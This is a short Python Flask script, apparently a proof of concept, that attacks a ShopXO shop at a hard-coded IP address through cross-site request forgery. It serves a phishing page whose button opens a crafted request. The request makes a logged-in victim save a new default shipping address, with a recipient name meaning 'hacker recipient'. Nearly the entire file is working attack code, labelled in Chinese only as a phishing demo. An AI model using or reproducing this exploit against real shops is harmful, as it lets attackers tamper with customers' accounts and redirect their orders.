from flask import Flask, Response

app = Flask(__name__)
# 目标 ShopXO 地址
TARGET = "http://43.134.141.60/"

@app.get("/")
def attack_page():

    payload_url = (
        f"{TARGET}/?s=useraddress/save"
        "&name=%E9%BB%91%E5%AE%A2%E6%8E%A5%E6%94%B6%E4%BA%BA"
        "&tel=13800000000"
        "&province=2"
        "&city=37"
        "&county=462"
        "&address=CSRF_SIMPLE_POC_TEST"
        "&is_default=1"
    )

    html = f"""
    <!doctype html>
    <html lang="zh-CN">
    <head><meta charset="utf-8"><title>系统组件同步</title></head>
    <body style="text-align:center; padding-top:100px; font-family:sans-serif;">
        <div id="status-box">
            <h2>这是一个钓鱼演示画面</h2>
            <button onclick="executeAttack()" style="padding:15px 50px; background:#007bff; color:white; border:none; border-radius:5px; cursor:pointer;">
                钓鱼按钮
            </button>
        </div>

        <script>
            function executeAttack() {{

                window.open("{payload_url}", "_blank");
            }}
        </script>
    </body>
    </html>
    """
    return Response(html, mimetype="text/html")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=80)